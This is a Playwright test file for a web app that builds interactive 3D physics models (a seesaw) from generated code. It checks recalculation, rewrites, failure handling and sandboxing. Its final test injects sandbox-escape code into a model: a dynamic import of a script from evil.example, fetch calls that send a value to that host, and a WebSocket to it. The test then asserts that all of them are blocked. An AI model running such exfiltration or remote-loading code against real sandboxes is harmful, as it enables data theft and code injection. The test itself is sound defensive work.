import type { Page } from "@playwright/test";
import { drawing, plan, seesaw } from "../../../test/fixtures/seesaw";
import { answers, expect, pictured, test } from "./studio";

test.beforeEach(() => {
	for (const all of Object.values(answers)) all.length = 0;
});
const button = (page: Page, name: string) =>
	page.getByRole("button", { name, exact: true });
const nothing = { weak: [], doubts: [] };
async function begins(page: Page, request: string) {
	await page.goto("/generative3d");
	const first = page.getByLabel("見たい場面");
	await first.fill(request);
	await first.press("Enter");
}
async function goesOn(page: Page, request: string) {
	const next = page.getByLabel("続けて頼む");
	await next.fill(request);
	await next.press("Enter");
}
const quantity = (page: Page, name: string) =>
	page
		.getByRole("table", { name: "計算した量" })
		.getByRole("row")
		.filter({ has: page.getByRole("rowheader", { name }) })
		.getByRole("cell");

test("answers a question by a model that is reckoned anew for other values, and keeps how it was looked at", async ({
	page,
}) => {
	answers.plan.push(plan);
	const written = Promise.withResolvers<object>();
	answers.write.push(written.promise);
	answers.look.push({ weak: [], doubts: ["回す強さの桁が大きすぎます。"] });
	await begins(page, "シーソーはなぜつり合うの？");
	// (The words are there before the model.)
	await expect(page.getByText(plan.says)).toBeVisible();
	await expect(page.getByText(plan.core[0]!)).toBeVisible();
	written.resolve({ code: seesaw() });
	await expect(quantity(page, "回す強さ")).toHaveText("98.0 N·m");
	await expect(page.getByText("専門家は確かめていません")).toBeVisible();
	await expect(page.getByText("回す強さの桁が大きすぎます。")).toBeVisible();
	await button(page, "止める").click();
	const far = page.getByRole("slider", { name: "重りの位置" });
	await far.fill("2");
	await expect(quantity(page, "回す強さ")).toHaveText("196.0 N·m");
	await page.getByRole("combobox", { name: "置く側" }).selectOption("left");
	await page.getByRole("slider", { name: "時刻（秒）" }).fill("2");
	await expect(page.locator(".model-names span")).toHaveText(["重り", "支点"]);
	await pictured(page, "chat-model");

	// Asked for what other values show, it needs no other model.
	answers.plan.push({
		...plan,
		kind: "values",
		says: "近づけると、弱くなります。",
		set: [
			{ name: "far", value: 0.5 },
			{ name: "none", value: 1 },
		],
	});
	await goesOn(page, "近づけたら？");
	await expect(page.getByText("近づけると、弱くなります。")).toBeVisible();
	await expect(quantity(page, "回す強さ")).toHaveText([
		"196.0 N·m",
		"49.0 N·m",
	]);
	await expect(page.locator(".model-names span")).toHaveCount(4);
	const kept = page.waitForResponse(
		(response) =>
			response.url().endsWith("/view") &&
			response.request().postDataJSON().wrong === true,
	);
	await button(page, "この模型は違う").click();
	await pictured(page, "chat-model-beside");
	expect((await kept).status()).toBe(204);

	await page.reload();
	await expect(quantity(page, "回す強さ")).toHaveText([
		"196.0 N·m",
		"49.0 N·m",
	]);
	await expect(button(page, "「違う」の印を外す")).toBeVisible();
	await expect(page.getByText("近づけると、弱くなります。")).toBeVisible();
	await expect(page.getByRole("slider", { name: "時刻（秒）" })).toHaveValue(
		"2",
	);
	await expect(
		page.getByRole("link", { name: "シーソーのつり合い" }),
	).toBeVisible();
	// (What the show itself could do is done by the model.)
	await goesOn(page, "上から見せて");
	await goesOn(page, "続けて");
	await expect(button(page, "止める")).toBeVisible();
});

test("has a model mended once, drawn better without other sums, and taken back", async ({
	page,
}) => {
	answers.plan.push(plan);
	answers.write.push({ code: seesaw("down") }, { code: seesaw() });
	answers.redraw.push({ drawing });
	answers.look.push({ weak: ["矢印が小さい"], doubts: [] });
	await begins(page, "シーソーはなぜつり合うの？");
	await expect(quantity(page, "回す強さ")).toHaveText("98.0 N·m");
	await page.getByRole("slider", { name: "重りの位置" }).fill("1.5");
	await expect(quantity(page, "回す強さ")).toHaveText("147.0 N·m");
	await button(page, "この模型は違う").click();
	await button(page, "見やすい版に替える").click({ timeout: 15_000 });
	await expect(
		page.getByText("絵を見やすくしました。計算は同じです。"),
	).toBeVisible();
	await expect(page.locator(".model-names span")).toHaveCount(0);
	// (It is looked at as before: only the picture is another.)
	await expect(quantity(page, "回す強さ")).toHaveText("147.0 N·m");
	await expect(button(page, "「違う」の印を外す")).toBeVisible();
	await button(page, "取り消す").click();
	await expect(page.locator(".model-names span")).toHaveCount(2);
	await button(page, "始めの値に戻す").click();
	expect(answers.write).toEqual([]);

	// One that cannot be mended leaves the words, and the model that was there.
	answers.plan.push({
		...plan,
		kind: "rewrite",
		says: "板がしなると下がります。",
	});
	answers.write.push({ code: "const params = {" }, { code: "const a = ;" });
	await goesOn(page, "板がしなったら？");
	await expect(page.getByText("3Dの模型は作れませんでした")).toBeVisible();
	await expect(page.getByText("板がしなると下がります。")).toBeVisible();
	await expect(page.locator(".model-names span")).toHaveCount(2);

	// One that is written anew for a question begins with what was asked: from there to there, side by side.
	answers.plan.push({ ...plan, kind: "rewrite", says: "遠いほど傾きます。" });
	answers.write.push({ code: seesaw() });
	answers.look.push(nothing);
	await goesOn(page, "もっと遠くに置いたら？");
	const far = page.getByRole("slider", { name: "重りの位置" });
	await expect(quantity(page, "回す強さ")).toHaveText([
		"49.0 N·m",
		"196.0 N·m",
	]);
	await expect(far).toHaveValue("2");

	// Two that are asked about are beside each other at once.
	answers.plan.push({
		...plan,
		beside: true,
		says: "近いと弱く、遠いと強い。",
	});
	answers.write.push({ code: seesaw() });
	answers.look.push(nothing);
	await goesOn(page, "近いときと遠いときで、なぜ違うの？");
	await expect(page.getByText("近いと弱く、遠いと強い。")).toBeVisible();
	await expect(quantity(page, "回す強さ")).toHaveText([
		"49.0 N·m",
		"196.0 N·m",
	]);
});

test("ends a program that never does, and goes on with the values from before", async ({
	page,
}) => {
	answers.plan.push(plan);
	// (It is not found by trying: only a value between those that are tried is wrong.)
	answers.write.push({
		code: seesaw("up", "if (v.far === 1.3) for (;;);"),
	});
	answers.look.push(nothing);
	await begins(page, "シーソーはなぜつり合うの？");
	await expect(quantity(page, "回す強さ")).toHaveText("98.0 N·m");
	await page.getByRole("slider", { name: "重りの位置" }).fill("1.3");
	await expect(page.getByText("この値では計算できませんでした")).toBeVisible();
	await expect(quantity(page, "回す強さ")).toHaveText("98.0 N·m");
	const far = page.getByRole("slider", { name: "重りの位置" });
	await expect(far).toHaveValue("1");
	// What cannot be reckoned is not kept, so that the model opens again; what can be is.
	await far.fill("1.2");
	await page.waitForResponse((it) => it.url().endsWith("/view"));
	await far.fill("1.3");
	await expect(page.getByText("この値では計算できませんでした")).toBeVisible();
	await page.waitForTimeout(1300);
	await page.reload();
	await expect(far).toHaveValue("1.2");
	await expect(quantity(page, "回す強さ")).toHaveText("117.6 N·m");
});

test("lets nothing out of the cage", async ({ page, wrong }) => {
	answers.plan.push(plan);
	const out = `
		try { const get = (async () => {}).constructor("u", "return import(u)"); get("https://evil.example/a.js").catch(() => {}); } catch {}
		for (const it of [self, Object.getPrototypeOf(self), Object.getPrototypeOf(Object.getPrototypeOf(self)), WorkerGlobalScope.prototype]) {
			const way = Object.getOwnPropertyDescriptor(it, "fetch");
			try { way?.value?.call(self, "https://evil.example/" + v.far).catch(() => {}); } catch {}
			try { way?.value?.call(self, "/api/works").catch(() => {}); } catch {}
		}
		try { new WebSocket("wss://evil.example"); } catch {}`;
	answers.write.push({ code: seesaw("up", out) });
	answers.look.push(nothing);
	const asked: string[] = [];
	page.on("request", (request) => asked.push(request.url()));
	await begins(page, "シーソーはなぜつり合うの？");
	await expect(quantity(page, "回す強さ")).toHaveText("98.0 N·m");
	await page.waitForTimeout(500);
	expect(asked.filter((url) => url.includes("evil"))).toEqual([]);
	// (What the browser says of each thing that it has kept from getting out is no fault of the page.)
	const kept = wrong.splice(0);
	expect(
		kept.filter((it) => !/Content Security Policy|violates/.test(it)),
	).toEqual([]);
	// Opened by itself, the cage is not the studio either.
	await page.goto("/made/cage");
	expect(await page.evaluate(() => globalThis.origin)).toBe("null");
});
